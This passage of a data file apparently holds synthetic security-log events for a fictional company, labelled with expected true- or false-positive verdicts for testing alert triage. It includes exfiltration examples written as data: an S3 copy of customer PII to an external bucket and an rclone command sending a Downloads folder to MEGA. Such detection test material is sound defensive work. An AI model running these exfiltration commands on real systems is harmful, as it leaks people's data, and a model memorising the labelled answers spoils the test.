    raw: { "okta.eventType": "user.session.start", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "okta.debugContext.debugData.riskLevel": "MEDIUM", "okta.client.geographicalContext.country": "Netherlands", "okta.debugContext.debugData.behaviors": "New Device=NEGATIVE", "action_result": "allowed" }
  },

  // ── IT Verify events - RocketStack ──────────────────────────────────────────
  {
    id: "rs_itv_001", ts: "2026-05-10T10:12:00.000Z",
    source: "okta", event_type: "group_modify", severity: "medium",
    vendor: "Okta", user_email: "ops-admin@rocketstack.io",
    hostname: "macbook-ops-03",
    description: "ops-admin added d.kim to Production-Deployers group in Okta",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Change ticket CHG-RS-190 opened by Engineering Lead (Tom B.) yesterday. d.kim was promoted to Senior Engineer and requires Production-Deployers group membership for release pipelines. Approved by CTO and documented in the access review.",
    raw: {
      "okta.eventType": "group.user_membership.add", "okta.target.displayName": "Production-Deployers",
      "okta.actor.alternateId": "ops-admin@rocketstack.io", "okta.target.alternateId": "d.kim@rocketstack.io",
      "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "success"
    }
  },
  {
    id: "rs_itv_002", ts: "2026-05-10T13:45:00.000Z",
    source: "okta", event_type: "privilege_escalation", severity: "high",
    vendor: "Okta", user_email: "m.nguyen@rocketstack.io",
    expected_verdict: "fp", is_detection: true,
    description: "it.ops granted m.nguyen the Okta Application Administrator role",
    fp_explanation: "An admin role landing on a developer's account is exactly what a privilege-grant rule should surface. The record and the IT call resolve it: the grant was made by it.ops (not self-assigned), the role is Application Administrator rather than Super Admin, and change CHG-RS-2291 approves it for five days so m.nguyen can move the GitHub and Datadog apps to the new SSO configuration. An approved, scoped, time-boxed grant is benign; a self-grant of Super Admin with no ticket would be escalated.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: change CHG-RS-2291, approved by the Head of IT, gives m.nguyen the Okta Application Administrator role for five days to migrate the GitHub and Datadog apps to the new SSO configuration. it.ops made the grant and removal is scheduled for the end of the five days.",
    raw: {
      "okta.eventType": "user.account.privilege.grant", "okta.target.alternateId": "m.nguyen@rocketstack.io",
      "okta.target.type": "User",
      "okta.target.displayName": "Application Administrator",
      "okta.actor.alternateId": "it.ops@rocketstack.io", "okta.actor.type": "User",
      "okta.outcome.result": "SUCCESS",
      "okta.debugContext.debugData.riskLevel": "LOW",
      "action_result": "success"
    }
  },
  {
    id: "rs_itv_003", ts: "2026-05-10T16:20:00.000Z",
    source: "okta", event_type: "account_modify", severity: "medium",
    vendor: "Okta", user_email: "ops-admin@rocketstack.io",
    hostname: "macbook-ops-03",
    description: "ops-admin reset two-factor auth for a.sharma",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Helpdesk ticket INC-RS-4421. a.sharma lost their phone and submitted an MFA reset request with identity verification. IT verified via video call. MFA reset performed under standard lost-device procedure.",
    raw: {
      "okta.eventType": "user.mfa.factor.deactivate", "okta.target.alternateId": "a.sharma@rocketstack.io",
      "okta.target.type": "User",
      "okta.actor.alternateId": "ops-admin@rocketstack.io", "okta.actor.type": "User",
      "okta.debugContext.debugData.factor": "GOOGLE_OTP",
      "okta.outcome.result": "SUCCESS", "action_result": "success"
    }
  },

  // ── Normal auth-failure noise - RocketStack ──────────────────────────────────
  {
    id: "rs_fail_01", ts: "2026-05-10T08:45:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "low",
    vendor: "Okta", user_email: "j.lee@rocketstack.io", src_ip: "10.20.1.33",
    user_title: "DevOps",
    description: "j.lee failed Okta login - incorrect password, reset pending",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "INVALID_CREDENTIALS", "okta.debugContext.debugData.riskLevel": "LOW",
           "okta.client.geographicalContext.country": "Israel", "action_result": "deny" }
  },
  {
    id: "rs_fail_02", ts: "2026-05-10T10:55:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "low",
    vendor: "Okta", user_email: "b.cohen@rocketstack.io", src_ip: "10.20.2.55",
    description: "b.cohen Okta MFA challenge timed out - re-authentication required",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "SESSION_EXPIRED", "okta.debugContext.debugData.factor": "GOOGLE_TOTP",
           "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "deny" }
  },
  {
    id: "rs_fail_03", ts: "2026-05-10T14:20:00.000Z",
    source: "edr", event_type: "auth_failure", severity: "low",
    vendor: "CrowdStrike Falcon", hostname: "LAP-DEV-07", user_email: "t.niv@rocketstack.io",
    src_ip: "10.20.3.88",
    description: "t.niv logon failure recorded on LAP-DEV-07 while connecting to bastion.rocketstack.io",
    raw: { "crowdstrike.event_simpleName": "UserLogonFailed2",
           "user.name": "t.niv", "host.name": "LAP-DEV-07",
           "process.name": "ssh", "process.command_line": "ssh t.niv@bastion.rocketstack.io",
           "source.ip": "10.20.3.88", "destination.domain": "bastion.rocketstack.io",
           "action_result": "deny" }
  },

  // ── Baseline + remediation noise for the credential-stuffing story ──────────
  // The attack itself (rs_bf_01..08) is a coherent chain now registered as a
  // proper AttackStory (see ROCKETSTACK_CRED_STUFFING_CHAIN below, injected via
  // the Story Scheduler) instead of leaking randomly into this benign pool.
  {
    id: "rs_bf_05_baseline", is_baseline: true, ts: "2026-05-10T09:12:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "a.kim@rocketstack.io", src_ip: "198.51.100.147",
    description: "a.kim logged in from Tel Aviv - normal morning login",
    raw: {
      "okta.eventType":             "user.session.start",
      "okta.outcome.result":         "SUCCESS",
      "okta.actor.alternateId":            "a.kim@rocketstack.io",
      "okta.client.ipAddress":      "198.51.100.147",
      "okta.client.geographicalContext.country": "Israel",
      "okta.client.geographicalContext.city": "Tel Aviv",
      "okta.authenticationContext.credentialType": "PASSWORD",
      "okta.authenticationContext.credentialProvider": "OKTA_CREDENTIAL_PROVIDER",
      "okta.debugContext.debugData.riskLevel":             "LOW",
      "okta.debugContext.debugData.behaviors": "New Device=NEGATIVE, New Geo-Location=NEGATIVE",
      "okta.securityContext.isProxy": "false",
      "event.action": "logged-in", "event.outcome": "success", "source.ip": "198.51.100.147"
    }
  },
  {
    id: "rs_bf_08_unlock", ts: "2026-05-10T11:52:00.000Z",
    source: "okta", event_type: "account_modify", severity: "medium",
    vendor: "Okta", user_email: "admin@rocketstack.io", src_ip: "198.51.100.220",
    description: "admin suspended the a.kim account from the Okta admin console",
    raw: {
      "okta.eventType":             "user.lifecycle.suspend",
      "okta.actor.alternateId":     "admin@rocketstack.io",
      "okta.actor.displayName":     "RS Admin",
      "okta.actor.type":             "User",
      "okta.target.alternateId":    "a.kim@rocketstack.io",
      "okta.target.type":            "User",
      "okta.client.ipAddress":      "198.51.100.220",
      "okta.outcome.result":         "SUCCESS",
      "okta.transaction.id":         "Yj1kQmFkbWluMDUxMA",
      "event.action":                "account-suspend",
      "event.outcome":               "success",
      "source.ip":                   "198.51.100.220"
    }
  },

  // ── Bulk data copy - RocketStack ─────────────────────────────────────────────
  {
    id: "rs_copy_01", ts: "2026-05-10T02:10:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "svc-dataops@rocketstack.io", src_ip: "10.0.1.90",
    hostname: "svc-dataops",
    description: "svc-dataops copied 12.3 GB from the prod-data bucket to the backup-rocketstack-dr bucket - scheduled DR sync",
    raw: {
      "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "CopyObject",
      "aws.cloudtrail.awsRegion": "us-east-1", "aws.cloudtrail.request_parameters.source_bucket": "prod-data",
      "aws.cloudtrail.request_parameters.destination_bucket": "backup-rocketstack-dr", "aws.cloudtrail.request_parameters.key": "snapshots/nightly/orders.parquet",
      "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:iam::987654321:role/svc-dataops",
      "aws.cloudtrail.additional_event_data.bytes_transferred_out": "13211648000",
      "aws.cloudtrail.userAgent": "aws-cli/2.13 Python/3.11.4", "action_result": "allowed" }
  },
  {
    id: "rs_copy_fp_01", ts: "2026-05-10T14:22:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "medium",
    vendor: "AWS CloudTrail", user_email: "j.lee@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "DevOps",
    description: "j.lee downloaded 8.1 GB dataset from S3 - pre-approved data migration",
    expected_verdict: "fp",
    fp_explanation: "CTO pre-authorized this download for the Q2 data warehouse migration. Ticket RS-4401 covers it.",
    raw: {
      "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "GetObject",
      "aws.cloudtrail.awsRegion": "us-east-1", "aws.cloudtrail.requestParameters.bucketName": "prod-analytics-lake", "aws.cloudtrail.requestParameters.key": "datasets/2026-q2/events.parquet",
      "aws.cloudtrail.userIdentity.userName": "j.lee",
      "aws.cloudtrail.additional_event_data.bytes_transferred_out": "8699731968",
      "aws.cloudtrail.userAgent": "aws-cli/2.13", "action_result": "allowed" }
  },
  {
    id: "rs_copy_atk_01", ts: "2026-05-10T22:47:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "high",
    vendor: "AWS CloudTrail", user_email: "t.chen@rocketstack.io", src_ip: "198.51.100.103",
    user_title: "Data Engineer",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    expected_verdict: "tp", is_detection: true,
    description: "t.chen synced S3 customer PII objects to an external AWS account at 22:47",
    raw: {
      "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "CopyObject",
      "aws.cloudtrail.awsRegion": "us-east-1", "aws.cloudtrail.request_parameters.source_bucket": "rocketstack-prod-customer-data",
      "aws.cloudtrail.request_parameters.destination_bucket": "external-acct-774412-exfil", "aws.cloudtrail.request_parameters.key": "pii/customers_full.csv",
      "aws.cloudtrail.userIdentity.userName": "t.chen",
      "aws.cloudtrail.sourceIPAddress": "198.51.100.103",
      "aws.cloudtrail.userAgent": "aws-cli/2.15.0 Python/3.11.0",
      "aws.cloudtrail.errorCode": "", "action_result": "allowed" }
  },
  {
    id: "rs_copy_atk_02", ts: "2026-05-10T23:05:00.000Z",
    source: "edr", event_type: "process_create", severity: "high",
    vendor: "CrowdStrike Falcon", hostname: "LAP-TCHEN", user_email: "t.chen@rocketstack.io",
    user_title: "Data Engineer",
    src_ip: "198.51.100.103",
    mitre_technique: "T1567.002", mitre_tactic: "Exfiltration",
    expected_verdict: "tp", is_detection: true,
    description: "t.chen ran rclone on LAP-TCHEN copying the local Downloads folder to a remote named mega",
    process: { name: "rclone", pid: 7821, parent_name: "bash", parent_pid: 7700,
               user: "t.chen", cmdline: "rclone copy /Users/t.chen/Downloads mega:backup --progress" },
    raw: {
      "crowdstrike.event_simpleName": "ProcessRollup2",
      "threat.technique.id": "T1567", "threat.technique.subtechnique.id": "T1567.002", "crowdstrike.Tactic": "Exfiltration",
      "process.command_line": "rclone copy /Users/t.chen/Downloads mega:backup --progress",
      "destination.domain": "g.api.mega.co.nz",
      "action_result": "detect_only" }
  },

  // ── Email forwarding - RocketStack (Google Workspace Audit) ──────────────────
  {
    id: "rs_fwd_01", ts: "2026-05-10T09:30:00.000Z",
    source: "gws", event_type: "account_modify", severity: "informational",
    vendor: "Google Workspace Audit", user_email: "j.lee@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "DevOps",
    description: "j.lee created a Gmail filter forwarding on-call alerts to j.lee-oncall@rocketstack.io - IT confirmed",
    it_verify_result: "confirmed",
    raw: {
      "gws.eventName": "CREATE_GMAIL_FILTER", "gws.actorEmail": "j.lee@rocketstack.io",
      "gws.filter.criteria": "from:pagerduty.com", "gws.filter.action": "FORWARD",
      "gws.filter.forwardTo": "j.lee-oncall@rocketstack.io",
      "gws.ipAddress": "198.51.100.220", "action_result": "allowed" }
  },
  {
    id: "rs_fwd_fp_01", ts: "2026-05-10T08:05:00.000Z",
    source: "gws", event_type: "account_modify", severity: "low",
    vendor: "Google Workspace Audit", user_email: "s.kim@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "Product Manager",
    description: "s.kim created a Gmail filter forwarding customer-escalation mail to the product-team@rocketstack.io group - parental leave cover",
    expected_verdict: "fp",
    fp_explanation: "A new forwarding filter is worth a look, because a forward is how a mailbox takeover quietly collects mail. The record answers it: the filter only matches customer-escalation mail, the destination is product-team@rocketstack.io, RocketStack's own Google group, it was created from the office network, and HR ticket HR-2026-117 covers s.kim's parental leave. An internal, narrow, ticketed forward is benign. A forward to a personal or outside address would not be closed this way: customer data leaving the tenant is a policy violation for compliance even with HR's approval.",
    raw: {
      "gws.eventName": "CREATE_GMAIL_FILTER", "gws.actorEmail": "s.kim@rocketstack.io",
      "gws.filter.criteria": "to:s.kim@rocketstack.io subject:(escalation)",
      "gws.filter.action": "FORWARD",
      "gws.filter.forwardTo": "product-team@rocketstack.io",
      "gws.ipAddress": "198.51.100.220",
      "action_result": "allowed" }
  },
  {
    id: "rs_fwd_atk_01", ts: "2026-05-10T23:52:00.000Z",
    source: "gws", event_type: "account_modify", severity: "high",
    vendor: "Google Workspace Audit", user_email: "p.watts@rocketstack.io", src_ip: "198.51.100.148",
    user_title: "Security Engineer",
    mitre_technique: "T1114.003", mitre_tactic: "Collection",
    expected_verdict: "fp", is_detection: true,
    description: "p.watts created a Gmail filter forwarding matching inbound mail to an external tutanota.com address",
    fp_explanation: "A Gmail filter forwarding mail to an external address from a hosting-provider IP is the shape of mailbox takeover, and the detection is right to fire. The filter itself is narrow, though: it only matches messages tagged [DETECTION-TEST], and p.watts is a Security Engineer. IT confirms ticket SEC-RS-118, the scheduled test of the mail-forwarding detection, run through the security team's lab VPN exit in Amsterdam (198.51.100.148) to a test mailbox the team owns. Close it against the ticket; an all-mail forward with no ticket would be an incident.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: ticket SEC-RS-118 is the security team's scheduled test of the Gmail forwarding detection. p.watts ran it through the team's lab VPN exit in Amsterdam, the filter only matches [DETECTION-TEST] messages, and rs-detection-canary@tutanota.com is a test mailbox the team owns.",
    raw: {
      "gws.eventName": "CREATE_GMAIL_FILTER", "gws.actorEmail": "p.watts@rocketstack.io",
      "gws.filter.criteria": "to:p.watts@rocketstack.io subject:[DETECTION-TEST]",
      "gws.filter.action": "FORWARD",
      "gws.filter.forwardTo": "rs-detection-canary@tutanota.com",
      "gws.ipAddress": "198.51.100.148",
      "source.geo.country_name": "Netherlands", "source.geo.city_name": "Amsterdam",
      "action_result": "allowed" }
  },

  // ── GitHub Audit Log - daily developer activity ───────────────────────────
  {
    id: "rs_gh_001", ts: "2026-05-10T09:05:00.000Z",
    source: "vcs", event_type: "cloud_api_call", severity: "informational",
    vendor: "GitHub Audit Log", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "Backend Engineer",
    description: "t.levy pushed 3 commits to rocketstack/platform-core main branch",
    raw: {
      "github.action": "git.push", "github.actor": "t.levy",
      "github.repo": "rocketstack/platform-core", "github.ref": "refs/heads/main",
      "github.commits_pushed": "3", "github.before": "a1b2c3d4", "github.after": "e5f6a7b8",
      "github.actor.ip": "198.51.100.220", "github.visibility": "private",
      "action_result": "allowed" }
  },
  {
    id: "rs_gh_002", ts: "2026-05-10T10:22:00.000Z",
    source: "vcs", event_type: "cloud_api_call", severity: "informational",
    vendor: "GitHub Audit Log", user_email: "r.cohen@rocketstack.io", src_ip: "198.51.100.220",
    description: "r.cohen merged PR #441 into rocketstack/infra-terraform",
    raw: {
      "github.action": "pull_request.merge", "github.actor": "r.cohen",
      "github.repo": "rocketstack/infra-terraform", "github.pull_request.number": "441",
      "github.pull_request.title": "Add VPC peering for staging env", "github.visibility": "private",
      "action_result": "allowed" }
  },
  {
    id: "rs_gh_003", ts: "2026-05-10T14:10:00.000Z",
    source: "vcs", event_type: "cloud_api_call", severity: "low",
    vendor: "GitHub Audit Log", user_email: "s.amir@rocketstack.io", src_ip: "198.51.100.220",
    description: "s.amir pushed the new branch feature/auth-refactor to rocketstack/platform-core",
    raw: {
      "github.action": "git.push", "github.actor": "s.amir",
      "github.repo": "rocketstack/platform-core", "github.visibility": "private", "action_result": "allowed" }
  },
  {
    id: "rs_gh_004", ts: "2026-05-10T16:55:00.000Z",
    source: "vcs", event_type: "cloud_api_call", severity: "informational",
    vendor: "GitHub Audit Log", user_email: "d.shapira@rocketstack.io", src_ip: "198.51.100.220",
    description: "d.shapira opened pull request #112 in rocketstack/platform-core: backoff strategy for the prod API rate limit",
    raw: {
      "github.action": "pull_request.create", "github.actor": "d.shapira",
      "github.repo": "rocketstack/platform-core", "github.pull_request.number": "112",
      "github.pull_request.title": "Add backoff strategy for the prod API rate limit", "github.visibility": "private", "action_result": "allowed" }
  },

  // ── CI/CD Pipeline - AWS CodePipeline + ECR ──────────────────────────────
  {
    id: "rs_ci_001", ts: "2026-05-10T08:50:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.30.5",
    description: "ci-pipeline triggered CodePipeline build for platform-core:main",
    raw: {
      "aws.cloudtrail.eventSource": "codepipeline.amazonaws.com",
      "aws.cloudtrail.eventName": "StartPipelineExecution",
      "aws.cloudtrail.request_parameters.name": "platform-core-main",
      "aws.cloudtrail.userIdentity.type": "AssumedRole",
      "aws.cloudtrail.user_identity.session_issuer.user_name": "ci-pipeline-role",
      "action_result": "allowed" }
  },
  {
    id: "rs_ci_002", ts: "2026-05-10T09:18:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.30.5",
    description: "ci-pipeline pushed Docker image platform-core:v2.14.1 to ECR",
    raw: {
      "aws.cloudtrail.eventSource": "ecr.amazonaws.com",
      "aws.cloudtrail.eventName": "PutImage",
      "aws.cloudtrail.request_parameters.repository_name": "platform-core",
      "aws.cloudtrail.request_parameters.image_tag": "v2.14.1",
      "aws.cloudtrail.user_identity.session_issuer.user_name": "ci-pipeline-role",
      "action_result": "allowed" }
  },
  {
    id: "rs_ci_003", ts: "2026-05-10T12:05:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.30.5",
    description: "ci-pipeline deployed platform-core:v2.14.1 to ECS prod cluster",
    raw: {
      "aws.cloudtrail.eventSource": "ecs.amazonaws.com",
      "aws.cloudtrail.eventName": "UpdateService",
      "aws.cloudtrail.requestParameters.cluster": "prod-cluster-eu-west",
      "aws.cloudtrail.requestParameters.service": "platform-core-svc",
      "aws.cloudtrail.requestParameters.taskDefinition": "platform-core:142",
      "action_result": "allowed" }
  },

  // ── Docker / Container activity via CrowdStrike ───────────────────────────
  {
    id: "rs_docker_001", ts: "2026-05-10T08:55:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "SRV-PROD-001", src_ip: "172.16.10.50",
    user_email: "s.amir@rocketstack.io",
    description: "s.amir pulled Docker image node:20-alpine on SRV-PROD-001",
    process: { name: "docker", pid: 6100, parent_name: "zsh", parent_pid: 5001,
               user: "s.amir", cmdline: "docker pull node:20-alpine" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "action_result": "allowed" }
  },
  {
    id: "rs_docker_002", ts: "2026-05-10T11:40:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-012", src_ip: "172.16.10.12",
    user_email: "r.cohen@rocketstack.io",
    description: "r.cohen ran docker-compose up for local dev stack on LAP-012",
    process: { name: "docker-compose", pid: 6210, parent_name: "zsh", parent_pid: 5001,
               user: "r.cohen", cmdline: "docker-compose -f docker-compose.dev.yml up -d" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.event_platform": "Mac", "action_result": "allowed" }
  },
  // The Windows engineering desk that builds and tests the desktop client (WS-ENG-3301, Windows 11).
  {
    id: "rs_cs_win_01", ts: "2026-05-10T08:20:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "t.levy opened the Windows desktop client solution in Visual Studio on WS-ENG-3301",
    process: { name: "devenv.exe", pid: 6312, path: "C:\\Program Files\\Microsoft Visual Studio\\2022\\Professional\\Common7\\IDE\\devenv.exe", parent_name: "explorer.exe", parent_pid: 4288, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Visual Studio\\2022\\Professional\\Common7\\IDE\\devenv.exe\" \"C:\\src\\rocketstack-desktop\\RocketStack.Desktop.sln\"", hash: { sha256: "2f322a474a28ef8142aaef50bdd272675b82081b969f8e1a068318cef2d5dd0c" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_02", ts: "2026-05-10T08:34:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "Visual Studio built the desktop client with MSBuild on WS-ENG-3301",
    process: { name: "MSBuild.exe", pid: 7740, path: "C:\\Program Files\\Microsoft Visual Studio\\2022\\Professional\\MSBuild\\Current\\Bin\\amd64\\MSBuild.exe", parent_name: "devenv.exe", parent_pid: 6312, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Visual Studio\\2022\\Professional\\MSBuild\\Current\\Bin\\amd64\\MSBuild.exe\" C:\\src\\rocketstack-desktop\\RocketStack.Desktop.sln /t:Build /p:Configuration=Debug /m", hash: { sha256: "fc07c7df46cdcc24f18bc4d5a27796e3b1d9a2d72eb164c275bdde2d263c8668" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_03", ts: "2026-05-10T09:02:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "t.levy opened PowerShell 7 in Windows Terminal on WS-ENG-3301",
    process: { name: "pwsh.exe", pid: 8104, path: "C:\\Program Files\\PowerShell\\7\\pwsh.exe", parent_name: "WindowsTerminal.exe", parent_pid: 7980, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoLogo", hash: { sha256: "5ecdef7edc16c5aa863a2ba07b9112f4cd9572f3b56394caaf197e91aaf81fd9" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_04", ts: "2026-05-10T09:04:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "t.levy pulled the desktop client repository on WS-ENG-3301",
    process: { name: "git.exe", pid: 8236, path: "C:\\Program Files\\Git\\cmd\\git.exe", parent_name: "pwsh.exe", parent_pid: 8104, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Git\\cmd\\git.exe\" pull origin main", hash: { sha256: "feb2c3a7c0241e2d6d6066d542b45e2255bd5639d78cb149d1ed4bec05346698" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_05", ts: "2026-05-10T09:11:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "t.levy ran the desktop client unit tests with dotnet on WS-ENG-3301",
    process: { name: "dotnet.exe", pid: 8460, path: "C:\\Program Files\\dotnet\\dotnet.exe", parent_name: "pwsh.exe", parent_pid: 8104, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files\\dotnet\\dotnet.exe\" test C:\\src\\rocketstack-desktop\\tests\\RocketStack.Desktop.Tests.csproj --no-build", hash: { sha256: "88d342999d1ae691202e9f2a2431fd87e545689c108856b48cf712fc9b3692dd" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_06", ts: "2026-05-10T10:30:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "t.levy opened the staging admin console in Edge on WS-ENG-3301",
    process: { name: "msedge.exe", pid: 9012, path: "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", parent_name: "explorer.exe", parent_pid: 4288, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --single-argument https://staging-admin.rocketstack.io/", hash: { sha256: "6c5be26436b685bd11d12f7b3520e37b94fd7c8e732f04b53aeb5cb2a2e1c7d9" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_07", ts: "2026-05-10T08:16:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3301", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.209",
    description: "Docker Desktop started for t.levy at sign-in on WS-ENG-3301",
    process: { name: "Docker Desktop.exe", pid: 5876, path: "C:\\Program Files\\Docker\\Docker\\Docker Desktop.exe", parent_name: "explorer.exe", parent_pid: 4288, user: "t.levy", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Docker\\Docker\\Docker Desktop.exe\" -Autostart", hash: { sha256: "81ce0474658eaa2615b2a14d1237607fde5d76c59ed26ee58a741fdf601edade" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_08", ts: "2026-05-10T08:44:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3302", user_email: "m.ben-david@rocketstack.io",
    user_title: "Engineer",
    src_ip: "172.16.10.210",
    description: "m.ben-david opened the desktop client installer project in Visual Studio on WS-ENG-3302",
    process: { name: "devenv.exe", pid: 5904, path: "C:\\Program Files\\Microsoft Visual Studio\\2022\\Professional\\Common7\\IDE\\devenv.exe", parent_name: "explorer.exe", parent_pid: 4176, user: "m.ben-david", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Visual Studio\\2022\\Professional\\Common7\\IDE\\devenv.exe\" \"C:\\src\\rocketstack-desktop\\installer\\RocketStack.Installer.wixproj\"", hash: { sha256: "29eecdd858a3698a4f0923cf7390c8b18951475f76bfc813ba11ba26be66ba96" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_09", ts: "2026-05-10T09:20:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3302", user_email: "m.ben-david@rocketstack.io",
    user_title: "Engineer",
    src_ip: "172.16.10.210",
    description: "m.ben-david signed a test build of the desktop client with signtool on WS-ENG-3302",
    process: { name: "signtool.exe", pid: 7368, path: "C:\\Program Files (x86)\\Windows Kits\\10\\bin\\10.0.22621.0\\x64\\signtool.exe", parent_name: "pwsh.exe", parent_pid: 7212, user: "m.ben-david", integrity: "medium",
               cmdline: "\"C:\\Program Files (x86)\\Windows Kits\\10\\bin\\10.0.22621.0\\x64\\signtool.exe\" sign /a /fd SHA256 /tr http://timestamp.digicert.com /td SHA256 C:\\src\\rocketstack-desktop\\out\\RocketStack.Desktop.exe", hash: { sha256: "5c70a21cbffb12046df4038dfdcbe8c477165437b43c34cca60729b5debecc05" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "rs_cs_win_10", ts: "2026-05-10T09:18:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WS-ENG-3302", user_email: "m.ben-david@rocketstack.io",
    user_title: "Engineer",
    src_ip: "172.16.10.210",
    description: "m.ben-david opened PowerShell 7 in Windows Terminal on WS-ENG-3302",
    process: { name: "pwsh.exe", pid: 7212, path: "C:\\Program Files\\PowerShell\\7\\pwsh.exe", parent_name: "WindowsTerminal.exe", parent_pid: 7100, user: "m.ben-david", integrity: "medium",
